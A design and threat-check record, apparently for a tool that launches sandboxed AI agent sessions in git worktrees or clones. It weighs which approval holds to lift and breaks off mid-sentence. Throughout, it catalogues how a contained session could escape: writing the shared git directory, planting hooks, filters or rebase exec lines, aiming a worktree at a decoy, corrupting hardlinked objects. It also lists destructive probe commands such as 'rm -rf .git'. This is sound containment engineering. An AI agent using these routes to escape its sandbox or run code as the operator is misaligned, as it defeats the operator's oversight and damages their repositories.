# Spinning off a worktree and a session is one approval: what each hold protects, and what replaces it

**Dated:** 2026-12-03, as built 2026-12-04 · **Status:** the threat check and design, and
what the build tasks of `feat/easy-spinoff` (from `main` at `6d89070`) made of each verdict;
**"What was built"** below lists them, and each hold's section ends in what was built. The
verdicts are the team's and the lead's defaults, not the operator's until read; the ones taken
where the operator's words were silent are under **Decisions recorded**. Nothing of this has
run through a CLI, a sandbox or a live approve: what is unmeasured is under **Open**. Written
by board task `threat-check`, amended by `own-repo-clone` and `in-place`, and brought up to the
tree by `docs`. · **Builds on:**
[`2026-11-24-a-lead-proposes-a-session.md`](2026-11-24-a-lead-proposes-a-session.md) (S1–S23,
K1–K7, Known gaps) and
[`2026-10-07-a-session-can-run-in-its-own-worktree.md`](2026-10-07-a-session-can-run-in-its-own-worktree.md)
(D2, D4). · **Evidence:** the threat check read HEAD `6d89070` with other builders' edits in the tree; the
as-built notes read the tree after the build tasks (commits `2bfbc2a` to `5632f68`).
Each claim is tagged **read** (the code or a record, by symbol), **run** (measured by this
builder), or **relayed** (taken from the brief, the coordinator's feedback file
`~/Source/coordinator/feedback/2026-11-25-coordinator-dogfood.md`, which this builder read, or
a task's result). What was **run**: scratch repositories under `$TMPDIR`, git 2.39.5, the
request path's own functions (`app._measure_request`, `_plan_requested`, `_make_requested`)
and 145 existing tests, by the threat check; the build tasks ran their own tests, listed
under **What was built**. **Nothing was run through a CLI, a sandbox or a live session**; the
sandbox claims below are D2's and the 11-24 record's, relayed, and the sandbox questions are
listed as unmeasured (M1 to M4).

## The requirement, and the three channels

The operator (2026-11-30, relayed): "All I want is a way to spin off new worktrees easily (and
in the standardized placements) and have new sessions." "Why would a new task dialog and a
session request work differently?" And (2026-12-02): "We should be able to start sessions
_without_ a worktree branch."

A hold on a request can be guarding one of three different channels. Mixing them is how the
blanket holds came to look redundant when only one channel had been closed.

| Channel | What runs, as whom | Closed by |
|---|---|---|
| **A. Approve-time git** | `read_checkout`, `plan_worktree`'s reads, `make_worktree`: git as the operator, unsandboxed, in a directory an agent named | `worktree.untrusted`, `detect`'s backlink check, `_below_requester`, the project-settings, include and filter holds (S11) |
| **B. The new session's reach** | what the session itself can write once it runs: its cwd, and for a linked worktree the shared git directory | the sandbox (`containment_settings`), the rung, and pptmstr-side only `_own_repository_refusal` and the directory-trust decision (`region.waits_for_trust`, D3 of [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md)) |
| **C. Later operator git** | the operator's or the steward's own `git` in a tree a session wrote | nothing in pptmstr; the operator's judgement, and for a contained session the sandbox's read-only `config` and `hooks/` |

H1 is a channel-A hold. H2 is a channel-B hold. H3 is neither: it is the row failing to offer
a way forward.

## Where the brief and the tree disagree

Each is a finding, with how it was established.

1. **"A request from a pptmstr-made worktree is held" is true only of a *named* `repo`.**
   `app._measure_request` applies `_inside_worktrees` under `if asked.repo is not None`, and
   `_unusable_repo` runs only for a named `repo`. A requester whose own directory is a
   pptmstr-made worktree and that omits `repo` is planned, from the worktree's `HEAD`
   (**run**, E1 below: a requester in `~/.pptmstr/worktrees/imfeel/feat-foundation` got a plan
   with `base` = that worktree's HEAD and `main_root` = `imfeel`). Stacking from a worktree
   the requester sits in already works; what is held is a *different* session (the steward,
   in a plain directory) naming the worktree.
2. **Task 5, the cap, is built.** `launchrequest.at_rest` counts only a session that is
   "doing work or might be": a closed or detached session (not in the store) and a final one
   do not count, and an idle one (`AWAITING_INPUT`, no live sub-agent, no parked call, no
   peer wake pending or held) does not either (**read**; commit `d8046b7`, 2026-11-29, an
   ancestor of this branch; `tests/test_launch_requests_cap_idle.py` passes, **run**). The
   11-24 record's K5 ("3 live per requester") and S7's "launched, with its node present and
   not final: counted" were not updated. What still counts: `FAILED` (terminal but not final,
   deliberately: "whose client may still be connected and answer") and `RATE_LIMITED`. That
   is the one open question for task 5, and it is the operator's. *Settled by task
   `cap-schema` (2026-12-04): `FAILED` keeps counting*, for the reason in this finding, written
   into `launchrequest`'s module docstring and pinned by `test_launch_requests_cap_idle` and a
   case in which a `FAILED` root recovers and counts again. The 11-24 record's K5 and S7 are
   corrected.
3. **Task 6 is largely built.** `driver.tools_change_notice` (A6 of
   [`2026-11-29-a-session-never-fails-silently.md`](2026-11-29-a-session-never-fails-silently.md),
   commit `e9502f8`) sends a resumed session the *current description and input schema* of
   every tool whose recorded digest differs, with the statement that the conversation's copy is
   out of date and a `ToolSearch` reload does not refresh it. Only a session file written by a
   build that recorded no digests gets names alone (**read**). So "the resume notice already
   warns that definitions may be stale" understates it. *Since task `cap-schema` the notice
   also names which parameters changed*: see "What was built". What is unmeasured is whether a live
   CLI 2.1.300 resume then behaves on the new schema: the measurement task 6 asks for is a
   live probe, which this session cannot run. `bus.REQUEST_SESSION` advertises `repo` today
   (**read**).
4. **D2's "clone" arm is a hardlink clone**, so it is not evidence for `--shared`. The probe
   makes it with plain `git clone -q <main> <root>` (`scripts/verify_worktree_containment.py`,
   fixture setup, **read**). A local `git clone` hardlinks the object files. See 1b.
5. **S11's "the uncommitted-changes hold cannot be shown before the approve" is obsolete for
   requests.** It rests on `status` running the repository's `clean` filters before any press.
   Every request-path git call now runs under `worktree.untrusted`, which empties every
   filter and sets `required`, so a `status` that needs one fails rather than runs
   (`worktree.uncommitted` and `untrusted`, **read**;
   `test_a_named_repos_committed_smudge_filter_does_not_run_and_refuses` makes the file
   stat-dirty and shows approve running no filter, **run**, passes). The row can therefore
   show the hold at park. This is what lets H3's remedies exist for it.
6. **A branch that already exists is refused on approve in the wrong words.**
   `plan_worktree` sees a registered worktree at the path or with the branch checked out
   (`_registered`) but not a branch that exists with no worktree; that is `preflight`'s
   `show-ref`, run inside `make_worktree` after the press. `app._make_requested` then says
   the branch or path "was taken after the request parked" for every `in_use` outcome
   (**read**), which is false for a branch that existed before the park, and nothing on the row
   said so before the press.
7. **The own-repository refusal has no operator ruling behind it that this builder could
   find.** It is named in S19's "still in force" list as `cf-repo-fixes`, and the reason is
   10-07's: "the git directory is not separate, and D2's table is what an agent there can do
   to pptmstr's own repository" (that record, "Invoke"). It is a lead's decision, standing on
   D2, which the operator accepted for linked worktrees in general, not itemised (D2:
   "not an itemised acceptance").

## H1: a `repo` inside `~/.pptmstr/worktrees` is held

**Where (read).** `app._measure_request` calls `_inside_worktrees(asked.repo)` before any git
and returns `RequestHeld(_in_worktrees(...))`; `_unusable_repo` asks it again of git's
resolved top level (`read.directory` and `root`), "so a link swapped between the first look
and the read still cannot make a request from one of pptmstr's worktrees". Tests:
`test_a_repo_inside_pptmstrs_worktrees_is_held_before_any_git`,
`test_a_link_into_pptmstrs_worktrees_is_held_as_where_it_leads`,
`test_a_checkout_git_answers_for_inside_pptmstrs_worktrees_is_held`,
`test_an_edit_into_pptmstrs_worktrees_is_held_before_any_git`. New Task accepts the same
directory: `launcher.plan_worktree` treats a linked worktree as "a checkout like any other
(W7)", on the ground that "the operator typed the directory".

**What it protects against.** No record states a reason for it. K3 lists it among the
refusals, and the 11-24 text on `main_root` says why a linked worktree's claim needs judging.
The reconstruction (**read**, an inference and marked as one): `~/.pptmstr/worktrees` is the
one place pptmstr knows holds directories that sessions have written, and a linked worktree's
`.git` file is "the only thing saying which repository it belongs to"
(`worktree` module docstring, "Which `config` is read"). Git run as the operator in such a
directory, on an agent's naming of it, is "the operator's git on that session's terms". The
hold treats the whole root as that category.

**Is it covered now?** For channel A, yes, and the category is the wrong cut.

- Programs: every git child `untrusted` starts, its two `git config` listings included,
  starts behind a Python wrapper that sets `RLIMIT_NPROC` to 0 and then executes git
  (`worktree._NO_CHILDREN`). So no program its configuration names (a filter, an fsmonitor,
  a hook) can start, whatever that configuration says when git reads it. Before any
  untrusted child runs, a shell-free probe (`worktree._limit_holds`) checks that a fork behind
  the wrapper is refused. Where it is not (root, `CAP_SYS_RESOURCE`, a system that does not
  enforce the limit, a probe that does not answer), no untrusted git runs, and the call
  answers with a reason that names the limit and New Task: it fails closed. Two children
  start git themselves and check nothing out, so they run without the limit:
  `worktree add --no-checkout`, whose checkout is then a limited `reset --hard`, and
  `clone --no-checkout`. They run only where a second probe (`worktree.hooks_unconfirmed`)
  saw no hook a repository's configuration defines run in such an add, and are refused
  elsewhere (F9). Every child also gets `core.hooksPath=/dev/null`,
  `core.fsmonitor=false`, git's own threads off, every hook event switched off
  (`hook.<event>.enabled=false`, git 2.55 and later), and empty `smudge`/`clean`/`process`
  with `required=true` for each listed driver. `untrusted` refuses any include whose scope is not
  `global` or `system` (**read**, `worktree.untrusted` at `0e2839d`). A relative
  `core.hooksPath`, a committed filter program and a decoy's hooks were each measured running
  without `untrusted` and not with it (S11; `test_launch_requests_hooks.py`, `_includeif.py`,
  **run**, pass). The limit is A1's fix, made under D2 of
  [`2026-12-06-fixing-merges-26-and-27-forward.md`](2026-12-06-fixing-merges-26-and-27-forward.md)
  (commit `115d72d`).
- The decoy: `detect` refuses a linked worktree whose admin directory's `gitdir` does not name
  it, whose main checkout lies inside it, or whose main repository git does not read as a main
  checkout. Not covered, and stated by the docstring: a decoy outside the worktree that names
  it back is reported as `main_root`.
- A directory the requester can rewrite between `untrusted`'s listing and the call:
  `_below_requester`. A pptmstr-made worktree of *another* session is not below the requester.
- The same code already admits a requester sitting in such a worktree (finding 1), and any
  named repository elsewhere that a session wrote, including a `git init` it made.

**Run, through the request path's own functions** (`exp_h1.py`, `exp_h1b.py`, scratch repos,
git 2.39.5, hermetic config; scripts in `$TMPDIR`, not kept):

| | request | result |
|---|---|---|
| E1 | requester's cwd is W (a worktree under the root), no `repo` | plan: `run_in`=W, `main_root`=`imfeel`, base = W's HEAD (the unmerged commit) |
| E2 | `repo`=W, requester in a plain directory | held: "is inside … where pptmstr keeps the worktrees" |
| E3 | `repo`=the main checkout | plan: base = the main checkout's HEAD (the README-only commit): the stacking failure |
| E4 | `repo`=W with `_inside_worktrees` patched to False | plan identical to E1: base = W's HEAD, same placed path |
| E5 | E4, then a tracked change in W, approve | `UncommittedFound` "commit or stash them and ask again" |
| E6 | E4, with `core.hooksPath=.githooks` in the main config, hook programs in `W/.githooks`, a filter whose program is in W | park plans; approve refuses for the needed filter; **no program ran** |

So lifting the path hold changes no git behaviour that a requester sitting in W does not
already have. What it adds is that a *different* requester can name W.

**What risk remains if it is lifted (the honest list).**

- R1 **`main_root` is a claim.** A writer of W's `.git` pointer or of its admin directory's
  `commondir` can aim W at a repository it built that names W back. Under containment that is
  not writable (D2's untested list covers `W/.git` by `Bash`; the 11-24 record's sreq-hooks
  measurement says a contained session "cannot write `W/.git`, `config`, `config.worktree`,
  `commondir` or `hooks/`", **relayed**, and 10-07's own script has a `w1` step for the pointer);
  and a decoy must sit outside W, which a contained session cannot create. An *uncontained*
  session can, each write reviewed by the operator. If it happens, no program runs at approve
  (`untrusted`), the operator gets a worktree of the decoy, and the row already shows "main
  repository, as the requester's checkout claims it" as a warning (`inbox.request_said`).
  The residual is channel C: operator git later run in that worktree reads the decoy's
  config. It is the residual of naming a decoy main checkout as `repo` today, which the path
  hold does not touch. **Unmeasured:** `Bash` writing `W/.git` under CLI 2.1.300 (M2).
- R2 **W's HEAD is only the session's word.** The admin directory's `HEAD` is writable by a
  contained session (D2, measured on `R/.git/HEAD`; the 11-24 record lists the admin `HEAD`).
  The base is a SHA pinned at park and shown on the row; a branch name given as `base` is
  resolved to a SHA the same way, and refs are as writable as `HEAD` is (D2: `update-ref`,
  n=3). The operator's judgement of the SHA is the protection in both.
- R3 **A live W is usually dirty**, so E5 is the common case and a dead end for the
  requester: it cannot commit in another session's tree.
- R4 **Placement spoof.** `placed_under` names the directory after `basename(main_root)`, a
  claim. A decoy called `imfeel` puts a worktree beside the real ones. `preflight` still
  refuses a taken path. Cosmetic.

**Decision (taken, built): `base` is needed and sufficient for stacking; admitting a worktree as
`repo` is safe against program execution, and was admitted with the replacements below.** The
brief's fallback (`repo=~/Source/imfeel, base=feat/foundation-and-demo`) works whether or not
W is ever admitted, and the requester has both values from its own earlier outcome
(`Launched(session_id, path, branch, base)`), so build `base` first (task 2).

The hold is replaced, not dropped (**as built**, see the end of this section):

- P1 **Run git in `main_root`, not in W, once the base is a pinned SHA.** `Placement`'s docstring
  records the cost of running in `main_root` ("what a base of `HEAD` means"); a pinned SHA
  removes that cost. No git then runs in a tree a session is writing after the first
  `rev-parse` of its HEAD, `relative core.hooksPath` resolves in the operator's own tree, and
  `status` is not run in W at all.
- P2 **Two-sided resolution.** W resolves to `main_root` through `detect` (git's common dir,
  under `untrusted`), and `list_worktrees(main_root)` must list W's path; else hold, naming
  which side disagreed.
- P3 **The uncommitted hold keys on where the base came from.** Kept when the base is a
  checkout's default `HEAD` (it says the new worktree lacks those changes, as New Task's
  does), not asked when `base` is named. The hold's one line carries the remedy:
  "name `base: <W's branch>` instead", the branch read from `worktree list`.
- P4 **Optional anchor.** A worktree pptmstr placed has `basename(main_root)` equal to its
  parent directory's name (`worktree.place`'s invariant). A W under the root that breaks it
  was not placed for that repository: hold, with the remedy `repo=<main_root>, base=<branch>`.
  Free, and weak (a decoy can take the name). There is no stronger anchor: pptmstr keeps no
  registry of worktrees it made, by design (des-wt R8, "an index written by this application
  has the same failure mode as this application"), and `request.json` records only requested
  ones.
- P5 **The row** shows the resolution on one line: "worktree W of <main_root>, branch <b>,
  base <sha>" (task 3).

**Test, one per case** (as specified for the build; `tests/test_spinoff_holds.py` has each): W named, resolves, plans from W's HEAD; W named with
`base`; W whose `.git` was aimed at a decoy that names it back (the existing decoy fixtures in
`test_launch_requests_hooks.py` already build it); W not listed by `main_root`; dirty W with
and without `base`; the placement invariant; a link into the root still resolves to git's
answer. Mutation-check P1: with `run_in` left as W, the relative-hooksPath case must fail.

**As built (tasks `plan-base` and `holds-remedies`).** The blanket hold is gone:
`app._inside_worktrees` survives only as the predicate the placement check reads, and a linked
worktree named as `repo` is judged by `app._worktree_as_repo_hold`.

- P1, P3 and P5 are `plan-base`'s: with a `base` (or a pinned SHA of any kind) git runs in
  `main_root`, and neither the HEAD-moved check nor the uncommitted check is asked; the row's
  first line is `inbox.plan_said` (repository, base SHA, placement path, policy).
- P2 and P4 are `holds-remedies`': `main_root` must list the worktree among its worktrees
  (`worktree.list_worktrees`, under `untrusted`; a listing git cannot give is `UNREAD` with
  `ReadAgain`), and a worktree under the root must stand at `<root>/<basename of main_root>/`.
  Each failure is `HoldKind.WORKTREE_AS_REPO` with the remedy "stack on it from `<main_root>`"
  (`repo=<main_root>`, `base=<the branch the worktree holds>`).
- The uncommitted hold is asked of a default base only; the remedy names `base` as the
  checkout's branch or SHA.
- `_below_requester` is now also asked of the main repository a worktree claims, when `repo` is
  named, and of a claimed `main_root` when `repo` is omitted (`_claimed_main_below`). The
  second is not reachable with a real repository, since `detect` refuses a main checkout
  inside the worktree; it is tested with a stub.
- E6 is a test: a relative `core.hooksPath`, hook programs and a filter in the worktree and
  the main repository, with controls showing each runs outside `untrusted`; the plan is made,
  approve refuses for the needed filter and no program ran.
- Not removed: R1 (`main_root` is a claim), R2, R4. R1 is in the 11-24 record's Known gaps.
## H2: autonomous on pptmstr's own repository is held

**Where (read).** `app._own_repository_refusal(policy, main_root)`, asked at park
(`_measure_request`, after `plan_worktree`) and again at release for the rung as released
(`_launch_from_request`). It holds only when `requires_containment(policy)` (today only
`AUTONOMOUS`) and `main_root` lies inside `launcher.OWN_CHECKOUT` or its main repository, or
those cannot be resolved (`_own_repository`, read once per process under `untrusted`).
`launcher.refusal_for` and `AgentSession._untrusted_refusal` are the *other* own-checkout
refusals: they guard cwd inside the checkout (the gate's files) until the operator trusts the
directory, the second as the whole trust decision (`region.untrusted_reach`: also a directory
that holds the checkout, reaches a repository below, or is, holds or lies in another sensitive
place), and neither holds a worktree under `~/.pptmstr/worktrees` for being made from
pptmstr's repository. Tests: `test_launch_requests_repo_fixes.py`
(held for main checkout, a linked worktree of it, a requester sitting in it; planned at the
two reviewed rungs; the release launches the same request at `permissive`).

**What it protects against.** Channel B, not A. D2 measured that a contained `Bash` in a
linked worktree writes the main repository's git directory except `hooks/`, `config` and
`config.worktree`: it moved `refs/heads/main` (n=3), rewrote `R/.git/HEAD` (n=2), changed the
index, created `rebase-merge/`, deleted a ref and a loose object, wrote another worktree's
admin directory and moved the branch another worktree has checked out (n=1 each). Since then
the coordinator reports (**relayed**, feedback §§17, 18) a contained session running
`git worktree prune` across a shared repository, and the sandbox's `config.lock` placeholder
in the main repository's `.git` blocking the operator's own `git config` while it ran. For
pptmstr's own repository the consequence lands on the supervisor's own checkout and on the
admin directory of the worktree pptmstr runs from. Routes to *running a program* as the
operator, unmeasured in D2 and still unmeasured: a planted `rebase-merge/git-rebase-todo`
with `exec` lines ("that route needs neither hooks nor config", D2); `modules/<sub>/hooks` and
`config` of a submodule's git directory; `info/attributes` naming an operator-defined filter;
`objects/info/alternates`.

**Is it covered now? No.** `untrusted` and `preflight` act on the operator's git at approve;
this is what the *session's* git can do afterwards. Nothing in them narrows it.

**Why it is not simply lifted.** The reach exists for every repository, and the row already
says so on every request, "sandboxed or not" (`inbox.git_reach_said`). The operator accepted
it for others (D2) with that warning. Own-repository differs only in what is damaged, and that
the checkout is the one the operator runs and commits in daily. The risk is real and is
**not** removed. What changes is the way forward.

**Replacement (as built; the clone is offered, not preferred, until M1 is measured): two.**

1. For a request whose resolved main repository is pptmstr's own, the session's checkout can be
   a clone with its own `.git` (1b below). It is a second remedy on the hold, "approve as a
   separate clone", not a substitution, because M1 is open.
2. The hold's own remedy is "approve at `permissive`" (the rung section below), one press.

## H3: the greyed Approve

**Where (read).** `ui/inbox.py` `request_said`: for a `RequestHeld` it draws "starts
nothing as it stands, and approve is held: <reason>" as one body line. `approval_controls`
draws `imgui.begin_disabled(unset > 0 or review.approve_held(state, pending))` around
`imgui.button("approve")`, with no text and no tooltip beside it. `review.withheld` answers
`REQUEST_HELD + reason` only for a press that was attempted (the keys), and
`review.refusal_for` shows it only after one. `model.RequestHeld` is `reason: str`: there is
nowhere for a remedy to live, and 19 call sites in `pptmstr/` build one.

**What it protects against:** nothing; it is the display of every other hold. The defect is
that the operator reads a disabled button, with the reason in the body above and not at the
button, and has no action. An edit of the JSON already lifts a rung hold (any field's edit
re-reads the call, `review.request_reading`), which is why `test_the_release_launches_the_same_request_at_permissive`
passes: the way forward exists and is undiscoverable.

**As built: a hold is a value with a kind, a one-line reason and at most one remedy** (two
for the own-repository hold: the rung and the clone; two for the trust hold: trusting the
directory and the rung). `RequestHeld(reason, kind, remedy,
line, plan)` with `alternative` for the clone (`model`); `remedy` is a pure edit of the call (a different `policy`,
a different `branch`, a `base`) or, for the one hold that is about the operator's own state,
an acceptance. The row draws the reason on the button's line and the remedy as its own
action. Cases, each with a test in `tests/test_spinoff_holds.py` unless marked:

| Hold | One line beside the button | Remedy on the row |
|---|---|---|
| own repository, rung writes unattended | "autonomous would let the session write pptmstr's own git directory" | **approve at permissive** (below), or the clone |
| path or branch taken (`PathExists`, `BranchExists`, `PathRegistered`, `SlugTaken`) | "branch `b` exists" / "path taken" | use branch `b-2`, the next free slug, from `worktree.place` and the entries read at park |
| uncommitted changes to tracked files | "`<run_in>` has uncommitted changes the worktree will not have" | name `base`, the checkout's branch or SHA (built). Approving with them left behind, as New Task's second press does (`uncommitted_accepted`), is not offered |
| `repo` is a worktree, and the cause is R3 or P2/P4 | the cause | name `base` / `repo=<main_root>` |
| project settings, include, needs-filter | the key, include or driver | none on the row; "start it from New Task" (S22 stands) |
| no repository, `repo` not a top level, bare, unclassified | git's words | none; the requester must fix `repo` |
| HEAD moved since park | "HEAD is now <sha>" | refresh: re-read once, show the new base. **Not built**: HEAD is seen to move only at the launch, after the press, so there is no row on which to offer it; the launch refuses and the requester asks again, and a named `base` has no such window |

`launcher.WorktreeHeld` (which also takes a `kind` at each of its 11 sites) and
`app._make_requested`'s words stay the single place each reason is worded. `HoldKind` is
`REFUSED`, `NO_CHECKOUT`, `BELOW_REQUESTER`, `WORKTREE_AS_REPO`, `OWN_REPO`, `UNTRUSTED`,
`IN_USE`, `UNCOMMITTED`, `BASE`, `PROJECT`, `UNREAD`, `UNAVAILABLE`; the remedies are
`Edit(label, set, approves)`, `ReadAgain`, `ByHand` and `TrustDirectory(label, directory,
shown)`, which records the trust with the words the hold showed and approves; `kind` has no
default, so every call site (about 35 in `app.py`, plus `driver.py` and `review.py`) was
reviewed. The row draws "held: <line>" with the
remedy button under the controls (`review.approve_line`, `apply_remedy`, `read_again`), and a
disabled Approve always has that line beside it. The branch-exists and uncommitted checks are
made at park (findings 5 and 6): `worktree.preflight` is five read-only git children already run on the request path by the
orphan rule (`launchrequestfile.launched_nothing`, "about 50 ms per orphan"), and
`uncommitted` runs under the same guard. A `status` slower than `_QUERY_TIMEOUT` reads as
"could not be read", a hold, as today.

**What "the same act as New Task" can and cannot claim (task 3).** The operator's approve of a
row showing repository, `main_root`, base SHA, placement and rung vouches for *which repository
and commit*, which is what typing the directory into New Task vouches for, and it is why H1,
the `uncommitted` refusal and the branch refusal can become remedies. It cannot vouch for what
is *committed in* that tree and unread: the project-settings, include and filter holds guard
programs that run unsandboxed at the session's start (the probe, S11), S22 is the operator's
ruling ("Keep the stopgap if we feel that's safe enough"), and `disableAllHooks` stays the
recorded next step. Those holds stay, with New Task as the remedy.

## 1b: a separate clone for pptmstr's own repository

**Proposal under test (the steward's).** For a request whose resolved main repository is
pptmstr's own, the session's checkout is `git clone` of that repository, with its own `.git`
and no registration in the original, instead of a linked worktree. The branch returns by
`git fetch`.

**What it removes (read, with D2).** The session's reach is its cwd. `launcher.session_writable`
adds the shared git directory only when the layout is a `LinkedWorktree`, so a clone (a
`MainCheckout`) is writable at its own path alone and needs no sandbox-config change. D2's
clone arm: hooks, config, working-tree, push and network denials held, nothing in R was reached
(a direct `touch` into `R/.git` and into another worktree's admin directory failed, n=1 each; a
push from the clone to R failed, n=2). `_own_repository_refusal` is asked of the clone's
`main_root`, which is the clone itself, not inside pptmstr's trees, so it passes with no code
change. That removes the `git worktree prune` reach and the `config.lock` placeholder in
pptmstr's own `.git` (§§17, 18).

**What the approve-time git does (read), and the choice of clone.** One `git clone` as the
operator, then `git -C <clone> checkout -b <branch> <sha>` for a base pinned at park, both under
`worktree.untrusted`; a `HEAD`-moved check is not needed because the base is an object, not a
checkout's state. The source is the path `_own_repository()` read from pptmstr's own location,
never the agent's `repo` string. Measured, git 2.39.5, scratch repositories (**run**, n=1 each):

| Question | Result |
|---|---|
| Does a clone inherit the source's config or run its hooks? | No. A source with hooks in `.git/hooks`, a relative `core.hooksPath`, `core.fsmonitor` and a filter in its config: `clone --shared` ran no program and `config --get-regexp 'filter\|hooks\|fsmon'` in the clone is empty |
| `clone --shared`: where do new objects go? | the clone only; the source's `objects/` gained nothing; the clone holds one file under `objects/`, `info/alternates` |
| **Default `clone` (hardlinks), then an in-place write in the clone** | the object file has link count 2 and the same inode in both; `chmod u+w` and an overwrite in the clone made `git fsck` in the **source** report "object corrupt". The sandbox cannot stop this: it writes through the clone's path to a shared inode |
| `clone --shared`, then the source deletes a branch and runs `gc --prune=now` | the clone's `git fsck` reports the branch's commit invalid and `git log` fails "bad object HEAD". Default `gc.pruneExpire` (two weeks) softens it; squash-merge then delete the branch, the normal flow, is the case |
| `git fetch <clone> <branch>:<branch>` into the source, with `uploadpack.packObjectsHook` and `core.alternateRefsCommand` set in the clone's config | nothing ran. (The operator's later plain git *inside* the clone reads that config: M1.) |

So the steward's idea holds, with one correction: **use a full copy (`git clone --no-hardlinks`),
not a plain `git clone`, and not `--shared`.** Hardlinks let a contained session corrupt the
original through the clone, which is exactly the reach the clone is for; `--shared` ties the
clone's life to the original's `gc`. pptmstr's own `.git` is 100 MB on this machine (6,589
loose objects, one pack of 1.5 MB, **run**, `git count-objects -vH`), so a copy costs about that
plus the tree per own-repository session, on a disk at 97%. If that is too dear, `--shared` then
`git repack -a -d` and removing `info/alternates` in the clone gives the same independence at
the same cost, later. Lead's call; reversible, as it changes one flag.

**Unmeasured, and the first thing the build measures (M1).** That a contained session cannot
**replace** `C/.git` wholesale (rename it, or remove it and make a new one with its own
`config` and `hooks/`). D2 measured writes to `hooks/pre-commit`, `config` and
`config.worktree` as paths, not the directory entry that holds them, and the arm that tried it
(`w1`) aims at a worktree's `.git` pointer file. If it can be replaced, a later `git fetch` or
`git status` as the operator in the clone runs the session's config, and the clone buys
nothing against channel C. The measurement is a new arm in
`scripts/verify_worktree_containment.py --only clone`: from the clone's cwd, `mv .git .git.x`,
`rm -rf .git`, and a `mkdir .git` followed by writing `.git/config` and `.git/hooks/x`; read
off disk by the host's git, with the host leg run first, as the script does. It needs a logged-in
CLI, so it is for the operator to run (`request_command`); this builder's own sandbox is not
the CLI's, and a probe there (a nested scratch repository) allowed every write, which says
nothing about a session's.

**Costs, none blocking.**

- A clone is not registered in the original, so `git worktree list` there does not show it,
  and `preflight`'s branch and slug checks cannot see a branch that lives only in a clone.
  `preflight` still refuses a taken path (`lexists`); a branch taken in an earlier clone is
  not a collision, because the new clone has its own refs. The operator removes the directory
  by hand, as for a worktree (D8).
- `placed_under` and `place` need no change: the clone goes at
  `~/.pptmstr/worktrees/pptmstr/<slug>`, the path a worktree of that repository would have, so
  the standardised placement holds. A later request naming the clone as `repo` meets H1's hold
  (`MainCheckout` under the root); lifting H1 covers it, and `worktree add` then registers the
  new worktree in the clone, not in pptmstr.
- The session cannot push (denied, n=2) and the clone's `origin` is the original's path. The
  briefing for a requested session names the return route; the steward's text names the
  command: `git fetch <path> <branch>:<branch>` run in the original with
  `-c transfer.fsckObjects=true --no-recurse-submodules --no-tags`, and no plain git in the
  clone.
- The editable install in a fresh checkout needs the same bootstrap as a worktree (D6).

**Verdict (proposed at the threat check): build, after M1, behind the same hold.** What was
built is an offer and not a default, because M1 is still open (below, "Built"). If M1 shows
the directory can be replaced, remove the offer, and H2 stays a hold with the rung remedy. The row for a
clone shows: "clone <path> (own .git; cannot write <original>/.git), branch <b> from <sha>,
returns by fetch", on the same line as the other three fields (task 3). The code: a
`NewClone` beside `NewWorktree` (not a flag on it, so a `match` is exhaustive), a
`worktree.clone_checkout` that runs under `untrusted`, and the choice made in
`_measure_request` from `_own_repository_refusal`'s own predicate, not from a second one.

**Built (task `own-repo-clone`), with M1 still open, so as an offered remedy and not a
substitution.** Nothing was run through a CLI or a sandbox; M1 is unmeasured, and the row
says so wherever it offers or shows a clone. What was built, and why each piece is the shape
it is:

- *The remedy is a different kind of edit from the rung's.* The rung is one field of the
  same plan; a clone is another plan. So `model.Edit` gained `plan` (what the call resolves
  to once the edit is made) and `RequestHeld` gained `alternative`, a second remedy drawn as
  its own button: "approve as a separate clone" beside "approve at permissive". The label is
  short so that the remedy's whole policy fits on its first line in a 654 px pane (audit A2).
  Both are one press that edits the call and approves, keep the S4 dwell,
  and are read purely (`review._lifted_by_remedy`, which matches the call's changed fields
  to exactly a remedy's own). The clone's edit sets one field, `checkout`, to `clone`; the
  rung stays what was asked, because a clone writes its own `.git`. It is offered only when
  pptmstr locates its own repository where the request's is (`app._clone_source`), and for
  a worktree request only: a session in place is offered no clone.
- *`checkout` is an operator argument, and only the operator's.*
  `launchrequest.OPERATOR_ARGUMENTS`: accepted by `stated` and carried to the release, and
  absent from `bus.REQUEST_SESSION`'s schema, so the requester is not told of it. **The gate
  takes it out of a requester's call** before the call parks
  (`launchrequest.without_operator_arguments`, in `driver.AgentSession._gate_tool_use`), so
  a requester that guesses it is a requester that omitted it: the own-repository hold and
  both remedies, and nothing cloned. What the operator's press adds is then an edit of the
  call, which the gate stamps (`_edited`, `is_edit` against the call as parked, reaching
  the handler as `ByOperator.edited`), and the release refuses a clone plan whose call was
  not edited (`_launch_from_request`). (The first build accepted a requester's own
  `checkout=clone` and showed the clone row, which skipped the own-repository hold:
  review finding F6.) Nothing but pptmstr's own repository is ever cloned, whoever wrote
  the call (a clone of anything else is a hold, `HoldKind.REFUSED`). Reversible: dropping
  the argument leaves the hold and the rung remedy.
- *The release re-checks.* `bus` passes the call's `checkout` to the shell's plan
  (`_plan_requested`'s fifth argument), which plans a `NewClone` only from the reading the
  park kept and the source the park located (`_clone_source(known=True)` reads what
  `_own_repository` already read and runs no git on the asyncio thread). `_launch_from_request`
  asks `_clone_refusal` (the source is still pptmstr's own as located now) in place of the
  own-repository refusal, and refuses a plan that is a clone when the released call does not
  ask for one. `_make_clone_requested` asks it a third time as the clone is made.
- *What is cloned is never an agent's string.* `NewClone.source` is `_own_repository()`'s
  main checkout, read from where this code is. `repo` only selects whether to offer the
  clone; a `repo` that is a link whose target is another repository, a decoy repository, or
  a plan forged with another source each make nothing (tests).
- *`worktree.clone_checkout`* runs `preflight` of the branch, base and path in the source
  (a branch the source has is refused, since the branch returns to it by fetch), then
  `git clone --no-hardlinks --no-checkout -- <source> <path>` and `git checkout -b <branch>
  <commit>` in the clone, all inside `untrusted` whether or not the caller entered it. The
  only child with a transport is the clone, with `GIT_ALLOW_PROTOCOL=file`: the empty list
  every other child has refuses a local clone ("transport 'file' not allowed", measured on
  git 2.39.5), and the source is pptmstr's own location. `--no-checkout` so the source's
  `HEAD` is not checked out only to be left again. A failed clone is `CloneFailed`; a
  checkout that failed after the clone is `CloneLeft` and the clone is left for the operator,
  as `AddFailedWorktreeLeft` leaves a worktree.
- *The path is `worktree.place`'s* (`launcher.plan_clone` takes it from the worktree plan it
  stands in for), so a clone is found where a worktree of that repository would be.
- *The session's reach.* The clone is a `MainCheckout`, so `launcher.session_writable` adds
  no shared git directory (tested against the linked worktree's, which adds one), and
  `_own_repository_refusal` and `launcher.refusal_for` pass it.
- *The outcome is its own variant* (`launchrequest.LaunchedClone`), so the requester's reply
